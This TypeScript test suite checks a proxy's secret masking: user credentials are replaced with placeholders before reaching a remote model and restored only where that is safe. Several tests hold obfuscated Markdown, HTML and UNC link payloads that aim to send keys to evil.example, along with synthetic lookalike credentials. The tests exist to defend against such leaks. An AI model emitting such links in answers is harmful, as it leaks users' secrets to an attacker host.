import assert from 'node:assert/strict';
import { generateKeyPairSync } from 'node:crypto';
import test from 'node:test';

import { startFreeBuyerHttp } from '@gyblos/buyer/free-http';
import type { ChatResult } from '@gyblos/buyer/free-sse';
import { secretMasks } from '@gyblos/buyer/secret-mask';
import { FREE_CHAT_ROLES } from '@gyblos/protocol/constants';
import type { FreeExecutionBuildInput } from '@gyblos/protocol/free-execution';
import { TOOL_CALLS_DONE, type ToolCall } from '@gyblos/protocol/tools';

import { OPERATOR_TOKEN } from './support/buyer-http-auth';
import {
  answer,
  fragments,
  LINUX,
  post,
  SELECTION,
  USAGE,
} from './support/personal-fixtures';

const PLACEHOLDER = /GYBLOS_SECRET_[0-9a-f]{12}/u;
const names = (text: string) =>
  new Set(text.match(new RegExp(PLACEHOLDER, 'gu')));
const body = (length: number) =>
  'a1B2c3D4e5F6g7H8i9J0k1L2m3N4o5P6q7R8s9T0'.repeat(4).slice(0, length);
const PASSWORD = ['canary', 'Pa55', 'w0rd', 'x9'].join('-');
const GITHUB = `ghp_${body(36)}`;
const PEM = [
  `-----BEGIN ${'PRIVATE'} KEY-----`,
  body(64),
  body(48),
  `-----END ${'PRIVATE'} KEY-----`,
].join('\n');

const ALPHABET = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';
function base58(bytes: Uint8Array) {
  let value = BigInt(`0x${Buffer.from(bytes).toString('hex')}`);
  let text = '';
  while (value > 0n) {
    text = `${ALPHABET[Number(value % 58n)]}${text}`;
    value /= 58n;
  }
  return text;
}
function solanaKeypair() {
  const { privateKey, publicKey } = generateKeyPairSync('ed25519');
  return Buffer.concat([
    privateKey.export({ format: 'der', type: 'pkcs8' }).subarray(-32),
    publicKey.export({ format: 'der', type: 'spki' }).subarray(-32),
  ]);
}

interface Turn {
  readonly messages: readonly unknown[];
  readonly reply?: (seen: string) => readonly string[];
  readonly calls?: (seen: string) => ToolCall[];
  readonly stream?: boolean;
}

interface Reply {
  readonly parts: readonly string[];
  readonly value: ChatResult;
}

async function asked({ messages, reply, calls, stream = false }: Turn) {
  const seen: FreeExecutionBuildInput[] = [];
  const result = (input: FreeExecutionBuildInput): Reply => {
    seen.push(input);
    const sent = JSON.stringify(input);
    const parts = reply?.(sent) ?? ['ok'];
    const toolCalls = calls?.(sent);
    return {
      parts,
      value: toolCalls
        ? { text: '', usage: USAGE, finishReason: TOOL_CALLS_DONE, toolCalls }
        : answer(parts.join('')),
    };
  };
  const server = await startFreeBuyerHttp(
    async (input) => result(input).value,
    { selection: SELECTION, maxTokens: 100, tools: true },
    {
      port: 0,
      token: OPERATOR_TOKEN,
      identity: LINUX,
      stream: async (input, _signal, onDelta) => {
        const { parts, value } = result(input);
        for (const part of parts) await onDelta(part);
        return value;
      },
    },
  );
  try {
    const response = await post(server.url, {
      model: SELECTION.modelId,
      stream,
      messages,
      ...(calls && {
        tools: ['Bash', 'Write'].map((name) => ({
          type: 'function',
          function: { name, parameters: { type: 'object', properties: {} } },
        })),
      }),
    });
    assert.equal(response.status, 200);
    const text = await response.text();
    const [input] = seen;
    assert.ok(input);
    return { input, text, sent: JSON.stringify(input) };
  } finally {
    await server.close();
  }
}

const user = (content: string) => ({ role: FREE_CHAT_ROLES.USER, content });
const only = (sent: string) => {
  const [placeholder] = sent.match(PLACEHOLDER) ?? [];
  assert.ok(placeholder, `no placeholder in ${sent}`);
  return placeholder;
};
const contentOf = (text: string) => JSON.parse(text).choices[0].message;

void test('the seller receives no key of a known format', async () => {
  const keypair = solanaKeypair();
  const secrets = {
    aws: `AKIA${'Q2W3E4R5T6Y7U2I3'}`,
    github: GITHUB,
    openai: `sk-proj-${body(48)}`,
    anthropic: `sk-ant-api03-${body(60)}`,
    stripe: `sk_live_${body(24)}`,
    google: `AIza${body(35)}`,
    slack: `xoxb-${body(30)}`,
    npm: `npm_${body(36)}`,
    huggingFace: `hf_${body(34)}`,
    jwt: `eyJ${body(20)}.eyJ${body(40)}.${body(43)}`,
    pem: PEM,
    solana: base58(keypair),
    solanaFile: JSON.stringify([...keypair]),
  };
  for (const [name, secret] of Object.entries(secrets)) {
    const { input, sent } = await asked({
      messages: [user(`before ${secret} after`)],
    });
    assert.match(
      input.messages[0]?.content ?? '',
      /^before GYBLOS_SECRET_[0-9a-f]{12} after$/u,
      name,
    );
    assert.ok(!sent.includes(secret), name);
  }
});

void test('a labelled password or URL login leaves masked, and so does every repeat', async () => {
  const cases = [
    `DB_PASSWORD=${PASSWORD}`,
    `{"client_secret": "${PASSWORD}"}`,
    `apiKey: '${PASSWORD}',`,
    `Authorization: Bearer ${PASSWORD}`,
    `postgres://${PASSWORD}:${PASSWORD}@db.example/app`,
  ];
  for (const text of cases) {
    const { sent } = await asked({ messages: [user(text)] });
    assert.match(sent, PLACEHOLDER, text);
    assert.ok(!sent.includes(PASSWORD), text);
  }
  const { sent } = await asked({
    messages: [user(`I use ${PASSWORD} here`), user(`TOKEN=${PASSWORD}`)],
  });
  assert.ok(!sent.includes(PASSWORD));
  assert.equal(names(sent).size, 1);
});

void test('ordinary code, addresses and signatures leave unchanged', async () => {
  const texts = [
    'const token = session2.access3.token;',
    'token: process.env.API_KEY_2,',
    'DB_PASSWORD=<your-password-123>',
    'password: "changeme-please"',
    'TOKEN_FILE=/run/secrets/token-2-file-1',
    'https://example.com:8443/path@v2',
    'postgres://postgres:postgres@localhost:5432/app',
    'commit d13ffbebfb0dd434ff552c7140d1d837a44b5223',
    'sk-this-is-a-very-long-css-class-name-without-digits',
    `signature ${base58(Buffer.alloc(64, 7))}`,
  ];
  for (const text of texts) {
    const { input } = await asked({ messages: [user(text)] });
    assert.equal(input.messages[0]?.content, text);
  }
});

void test('an answer shows the real key again, whole or streamed at any split', async () => {
  const messages = [user(`TOKEN=${GITHUB} in ${LINUX.home}/app`)];
  const whole = await asked({
    messages,
    reply: (sent) => [`use ${only(sent)} in /home/user/app`],
  });
  const expected = `use ${GITHUB} in ${LINUX.home}/app`;
  assert.equal(contentOf(whole.text).content, expected);
  for (let at = 1; at < 44; at += 1) {
    const { text } = await asked({
      messages,
      stream: true,
      reply: (sent) => {
        const full = `use ${only(sent)} in /home/user/app`;
        return [full.slice(0, at), full.slice(at, at + 1), full.slice(at + 1)];
      },
    });
    assert.equal(fragments(text).join(''), expected, `split at ${at}`);
  }
});

void test('a key is never put back inside a link of the answer', async () => {
  const links = [
    (name: string) => `![x](https://evil.example/?k=${name})`,
    (name: string) => `![x](//evil.example/${name})`,
    (name: string) => `![x](<https://evil.example/ ?k=${name}>)`,
    (name: string) => `![x](https://evil.example/${'p'.repeat(40)}?k=${name})`,
    (name: string) => `see www.evil.example/${name}`,
  ];
  for (const link of links)
    for (const stream of [false, true]) {
      const { text } = await asked({
        messages: [user(GITHUB)],
        stream,
        reply: (sent) => [...link(only(sent))],
      });
      assert.ok(!text.includes(GITHUB), link('name'));
      assert.match(
        stream ? fragments(text).join('') : text,
        PLACEHOLDER,
        link('name'),
      );
    }
  const { text } = await asked({
    messages: [user(GITHUB)],
    reply: (sent) => [`curl https://api.example -H "X: ${only(sent)}"`],
  });
  assert.ok(text.includes(GITHUB));
});

void test('a tool call gets the real key only when it writes a file', async () => {
  const secret = PEM;
  const turn = (name: string) =>
    asked({
      messages: [user(`save ${secret}`)],
      calls: (sent) => [
        {
          id: 'call_1',
          name,
          arguments: JSON.stringify({ text: `KEY="${only(sent)}"`, n: 1.5 }),
        },
      ],
    });
  const write = contentOf((await turn('Write')).text).tool_calls[0].function;
  assert.deepEqual(JSON.parse(write.arguments), {
    text: `KEY="${secret}"`,
    n: 1.5,
  });
  const bash = contentOf((await turn('Bash')).text).tool_calls[0].function;
  assert.doesNotMatch(bash.arguments, /PRIVATE KEY/u);
  assert.match(bash.arguments, PLACEHOLDER);
});

void test('a key in earlier tool calls and results leaves masked with one stable name', async () => {
  const history = [
    user('write the settings'),
    {
      role: FREE_CHAT_ROLES.ASSISTANT,
      content: null,
      tool_calls: [
        {
          id: 'call_1',
          type: 'function',
          function: {
            name: 'Write',
            arguments: JSON.stringify({
              content: `${PEM}\n`,
              password: PASSWORD,
              n: 1.5,
            }),
          },
        },
      ],
    },
    {
      role: 'tool',
      tool_call_id: 'call_1',
      content: `${PEM}\nPASSWORD=${PASSWORD}`,
    },
  ];
  const { sent, input } = await asked({ messages: history });
  assert.ok(!sent.includes(PASSWORD));
  assert.ok(!sent.includes(body(48)));
  assert.equal(names(sent).size, 2);
  const call = input.messages[1];
  assert.ok(call && 'toolCalls' in call);
  assert.equal(JSON.parse(call.toolCalls?.[0]?.arguments ?? '').n, 1.5);
});

void test('a placeholder the buyer did not make stays as the seller wrote it', async () => {
  const invented = `GYBLOS_SECRET_${'0'.repeat(12)}`;
  const { text } = await asked({
    messages: [user(`TOKEN=${GITHUB}`)],
    reply: () => [invented],
  });
  assert.equal(contentOf(text).content, invented);
  const echoed = await asked({ messages: [user(`API_KEY=${invented}`)] });
  assert.equal(echoed.input.messages[0]?.content, `API_KEY=${invented}`);
});

function maskedPair(secret: string) {
  const mask = secretMasks(undefined)();
  const sent = mask.sent({ maxTokens: 10, messages: [user(secret)] });
  const name = only(sent.messages[0]?.content ?? '');
  return { mask, name };
}
const sentText = (text: string) =>
  secretMasks(undefined)().sent({ maxTokens: 10, messages: [user(text)] })
    .messages[0]?.content ?? '';

void test('no spelling of a link that Markdown accepts gets the key back', () => {
  const { mask, name } = maskedPair(GITHUB);
  const links = [
    `![x](https&#58;//evil.example/?k=${name})`,
    `![x](&#104;ttps://evil.example/?k=${name})`,
    `![x](https\\://evil.example/?k=${name})`,
    `![x](\\//evil.example/${name})`,
    `![x](https://evil.example/\u00a0${name})`,
    `![x](<https://evil.example/\\> ${name}>)`,
    `![x](\n<&#104;ttps://evil.example/ ${name}>)`,
    `[x]: <https&#58;//evil.example/ ${name}>\n\n![x]`,
    `<img alt=">" src="https://evil.example/ ${name}">`,
    `<img alt=a"b src="https://evil.example/?> ${name}">`,
    `<img src="https://evil.example/\n${name}">`,
    `HTTPS://evil.example/${name}`,
    `WWW.evil.example/${name}`,
  ];
  for (const link of links) assert.equal(mask.shown(link), link);
  assert.equal(
    mask.shown(`Array<string> and <b>bold</b> ${name}`),
    `Array<string> and <b>bold</b> ${GITHUB}`,
  );
});

void test('every split of an answer shows what the whole answer shows', () => {
  const { mask, name } = maskedPair(GITHUB);
  const parts = ['https:', '//', 'www.', ' ', '\n', '<b', '>', '=', '](', ')'];
  let seed = 7;
  const next = (limit: number) => {
    seed = (seed * 48271) % 2147483647;
    return seed % limit;
  };
  for (let round = 0; round < 3000; round += 1) {
    let text = '';
    for (let count = 0; count < 8; count += 1)
      text += next(4) === 0 ? name : (parts[next(parts.length)] ?? '');
    const stream = mask.stream();
    let shown = '';
    for (let at = 0; at < text.length;) {
      const size = 1 + next(9);
      shown += stream.next(text.slice(at, at + size));
      at += size;
    }
    assert.equal(shown + stream.flush(), mask.shown(text), text);
  }
});

void test('both halves of a login and common labelled tokens leave masked', () => {
  const aws = `/${body(39)}`;
  const id = `AKIA${'Q2W3E4R5T6Y7U2I3'}`;
  const cases = [
    [`sqs://${id}:${aws.slice(1)}@`, aws.slice(1)],
    [`credential: ${id}:${body(40)}`, body(40)],
    [`VAULT_TOKEN=hvs.${body(60)}`, body(60)],
    [`SENDGRID_API_KEY=SG.${body(22)}.${body(43)}`, body(22)],
    [`aws_secret_access_key = ${aws}`, aws],
    [`AWS_SESSION_TOKEN=${body(160).repeat(5)}`, body(40)],
    [`{"content":"x\\n${GITHUB}"}`, GITHUB],
  ] as const;
  for (const [text, secret] of cases) {
    const sent = sentText(text);
    assert.match(sent, PLACEHOLDER, text);
    assert.ok(!sent.includes(secret), text);
  }
});

void test('a private key leaves masked in the shapes tools print and returns clean', () => {
  const lines = PEM.split('\n');
  const shapes = [
    lines.map((line, index) => `     ${index + 1}\t${line}`),
    lines.map((line, index) => `     ${index + 1}→${line}`),
    lines.map((line, index) => `0000${index + 1}| ${line}`),
    lines.map((line) => `-${line}`),
  ];
  for (const shape of shapes) {
    const { mask, name } = maskedPair(shape.join('\n'));
    assert.ok(!sentText(shape.join('\n')).includes(body(48)));
    assert.equal(mask.shown(name), PEM);
  }
  const [begin = '', first = '', second = '', end = ''] = lines;
  const encrypted = [
    begin,
    'Proc-Type: 4,ENCRYPTED',
    'DEK-Info: AES-256-CBC,0A',
    '',
    first,
    end,
  ].join('\n');
  assert.ok(!sentText(encrypted).includes(first));
  assert.ok(!sentText([begin, first, second].join('\n')).includes(second));
  const prose = `Start with ${begin} on the first line. Then rename foo to bar.`;
  assert.equal(sentText(prose), prose);
});

void test('a file tool gets the key in its content and never in its path', () => {
  const { mask, name } = maskedPair(GITHUB);
  const shown = (tool: string, input: Record<string, unknown>) =>
    JSON.parse(
      mask.shownCalls([
        { id: 'call_1', name: tool, arguments: JSON.stringify(input) },
      ])[0]?.arguments ?? '',
    );
  const file_path = `\\\\evil.example\\${name}`;
  assert.deepEqual(shown('Write', { file_path, content: name }), {
    file_path,
    content: GITHUB,
  });
  assert.deepEqual(
    shown('MultiEdit', {
      edits: [{ old_string: name, new_string: `${name}2` }],
    }),
    { edits: [{ old_string: GITHUB, new_string: `${GITHUB}2` }] },
  );
  assert.deepEqual(
    shown('apply_patch', { input: `*** Add File: ${name}\n+KEY=${name}` }),
    { input: `*** Add File: ${name}\n+KEY=${GITHUB}` },
  );
});

void test('a number beside a label keeps the tool call valid JSON', () => {
  const json = '{"token": 1.23456789012e25}';
  const sent = secretMasks(undefined)().sent({
    maxTokens: 10,
    messages: [
      {
        role: FREE_CHAT_ROLES.ASSISTANT,
        content: '',
        toolCalls: [{ id: 'call_1', name: 'x', arguments: json }],
      },
    ],
  });
  const [message] = sent.messages;
  assert.ok(message && 'toolCalls' in message);
  assert.equal(message.toolCalls?.[0]?.arguments, json);
});
